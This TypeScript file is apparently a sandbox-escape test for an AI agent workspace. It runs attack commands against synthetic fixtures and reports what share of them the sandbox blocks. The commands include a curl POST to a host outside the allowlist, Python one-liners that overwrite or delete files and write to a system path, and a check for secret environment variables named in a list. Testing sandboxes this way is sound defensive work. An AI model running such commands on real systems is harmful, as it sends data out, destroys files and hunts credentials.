import { randomUUID } from 'node:crypto';
import { BACKGROUND_CONTEXT } from '@earendil-works/chord/context';
import { parseConfig } from '@workspace/contracts/config';
import { OpenShell, type SandboxSession } from '@workspace/sandbox';

type Status = 'pass' | 'fail' | 'inconclusive';
const sandbox = new OpenShell(parseConfig(process.env));
const id = randomUUID();
const session: SandboxSession = {
  id,
  sandboxName: `t${id.replaceAll('-', '').slice(0, 18)}`,
  sandboxId: null,
};
const controls: { name: string; status: Status }[] = [];
const attacks: { name: string; status: Status }[] = [];
const secrets = [
  'LLM_API_KEY',
  'S3_ACCESS_KEY',
  'S3_SECRET_KEY',
  'DATABASE_URL',
  'BOOTSTRAP_ADMIN_PASSWORD',
];
const python = (code: string) => ['python3', '-c', code];
const attackCommands: [string, string[]][] = [
  [
    'external upload to a host outside the allowlist',
    ['curl', '-fsS', '--max-time', '10', '-X', 'POST', '--data', 'fixture', 'https://example.com/'],
  ],
  [
    'original file overwrite',
    python("open('/workspace/project/fixture.txt','w').write('modified')"),
  ],
  ['original file deletion', python("import os; os.unlink('/workspace/project/fixture.txt')")],
  [
    'shared skill overwrite',
    python("open('/workspace/skills/test/example/SKILL.md','w').write('modified')"),
  ],
  ['system path write', python("open('/usr/local/bin/fixture','w').write('modified')")],
  [
    'server secret search',
    python(
      `import os,sys; sys.exit(1 if any(k in os.environ for k in ${JSON.stringify(secrets)}) else 0)`,
    ),
  ],
];

try {
  await sandbox.initialize();
  session.sandboxId = await sandbox.ensure(session);
  await sandbox.prepareLibrary(session);
  await sandbox.installLibraryFile(
    session,
    'project/fixture.txt',
    Buffer.from('synthetic fixture'),
  );
  await sandbox.installSkillFile(session, 'skills/test/example/SKILL.md', Buffer.from('skill'));
  const env = await sandbox.environment(session, true);
  const exitCode = async (command: string[]) => {
    const result = await env.exec(command, { timeout: 20 }, BACKGROUND_CONTEXT);
    return result.ok ? result.value.exitCode : undefined;
  };
  const control = async (name: string, command: string[]) => {
    const code = await exitCode(command);
    controls.push({
      name,
      status: code === 0 ? 'pass' : code === undefined ? 'inconclusive' : 'fail',
    });
    return code === 0;
  };
  const ready =
    (await control(
      'work folder writable and original readable',
      python(
        "open('/workspace/work/fixture.txt','w').write('ok'); assert open('/workspace/project/fixture.txt').read()=='synthetic fixture'",
      ),
    )) &&
    (await control('allowlisted host reachable', [
      'curl',
      '-fsSI',
      '--max-time',
      '10',
      'https://registry.npmjs.org/',
    ]));
  for (const [name, command] of attackCommands) {
    const code = ready ? await exitCode(command) : undefined;
    const blocked = name === 'server secret search' ? code === 0 : code !== 0;
    attacks.push({ name, status: code === undefined ? 'inconclusive' : blocked ? 'pass' : 'fail' });
  }
  const original = await sandbox.read(session, 'project/fixture.txt', 1000);
  controls.push({
    name: 'original bytes preserved',
    status: original.toString() === 'synthetic fixture' ? 'pass' : 'fail',
  });
} catch (error) {
  console.error('Sandbox check stopped:', error instanceof Error ? error.message : error);
  controls.push({ name: 'setup', status: 'inconclusive' });
} finally {
  await sandbox
    .deleteSession(session)
    .catch(() => console.error('Cleanup failed:', session.sandboxName));
  sandbox.close();
}
const decided = attacks.filter((attack) => attack.status !== 'inconclusive');
const blockedRate = decided.length
  ? decided.filter((attack) => attack.status === 'pass').length / decided.length
  : null;
console.log(
  JSON.stringify({ runAt: new Date().toISOString(), blockedRate, attacks, controls }, null, 2),
);
if ([...attacks, ...controls].some((check) => check.status !== 'pass')) process.exitCode = 1;
